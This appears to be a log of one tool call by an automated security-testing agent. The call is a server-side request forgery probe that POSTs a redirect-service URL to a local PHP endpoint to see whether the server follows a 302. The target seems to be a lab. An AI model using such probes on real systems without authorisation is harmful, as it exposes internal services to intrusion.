# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察容器是否触达重定向服务并跟随 302；失败则证伪收口","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://172.19.0.1:4455/","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"identifier":"ssrf_redirect_chain_retest","next_movements":[{"content":"重定向服务已重启且本机 302 验证通过，立即执行 SSRF 重定向链测试","id":"redirect_rebind_1_3_7","op":"doing"},{"content":"触达即留档，全部证伪则记录否定结论收口","id":"conclude_1_3_7","op":"doing"}]}
```

